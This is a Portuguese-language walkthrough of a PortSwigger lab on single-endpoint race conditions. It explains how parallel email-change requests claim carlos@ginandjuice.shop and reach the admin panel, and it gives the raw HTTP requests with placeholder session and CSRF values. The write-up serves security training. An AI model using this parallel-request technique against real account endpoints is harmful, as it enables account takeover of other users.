# Lab 03 — Single-Endpoint Race Conditions

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/race-conditions/lab-race-conditions-single-endpoint  
**Categoria:** Race Conditions

## Objetivo
Reivindicar o endereço `carlos@ginandjuice.shop` para ganhar acesso ao painel de administração, explorando colisão de estado no endpoint de mudança de email.

## Vulnerabilidade
A aplicação armazena apenas um email pendente de confirmação por sessão. Quando duas requisições de mudança de email chegam simultaneamente ao mesmo endpoint, ocorre uma condição de corrida: a aplicação pode enviar o email de confirmação para o endereço que estava no banco (da primeira requisição) mas registrar o email da segunda requisição como pendente — ou vice-versa. Isso permite que o atacante receba um link de confirmação para um email que não controla.

## Passos para resolver
1. Faça login como `wiener`. Vá para "My account" > "Update email".
2. Atualize o email para `test@exploit-server.net` e capture a requisição `POST /my-account/change-email`. Envie para o Repeater.
3. **Técnica refinada com 2 requisições:**
   - Aba 1: `email=qualquer@exploit-server.net`
   - Aba 2: `email=carlos@ginandjuice.shop`
4. Envie o grupo em paralelo repetidamente até receber no Email Client um link de confirmação endereçado para seu servidor de exploit.
5. Clique no link de confirmação recebido.
6. Faça logout e login novamente. O painel admin está acessível.
7. Delete o usuário `carlos`.

## Payload / Script

**Aba 1 (endereço de recebimento — seu servidor):**
```
POST /my-account/change-email HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SEU-SESSION-COOKIE
Content-Type: application/x-www-form-urlencoded

email=qualquer%40exploit-server.net&csrf=SEU-CSRF
```

**Aba 2 (endereço alvo):**
```
POST /my-account/change-email HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SEU-SESSION-COOKIE
Content-Type: application/x-www-form-urlencoded

email=carlos%40ginandjuice.shop&csrf=SEU-CSRF
```

**Enviar em paralelo:** `Send group (parallel)` — repita até sucesso.

**Alternativa com mais requisições:**
```
Abas 1-18: test1@exploit-server.net, test2@... (variações)
Aba 19:    carlos@ginandjuice.shop
```

## Por que funciona
O endpoint de mudança de email executa operações sequenciais não atômicas:
1. Ler o email pendente atual da sessão
2. Gerar link de confirmação para o novo email
3. Enviar email de confirmação
4. Atualizar o email pendente na sessão

Durante a race window, duas requisições simultâneas podem fazer com que a etapa 3 (envio do email) use o valor de uma requisição enquanto a etapa 4 (atualização da sessão) usa o valor da outra. O resultado é que o link de confirmação chega para `qualquer@exploit-server.net` (que você controla), mas o email pendente registrado na sessão é `carlos@ginandjuice.shop`. Ao clicar no link, o email da conta é confirmado como `carlos@ginandjuice.shop`.
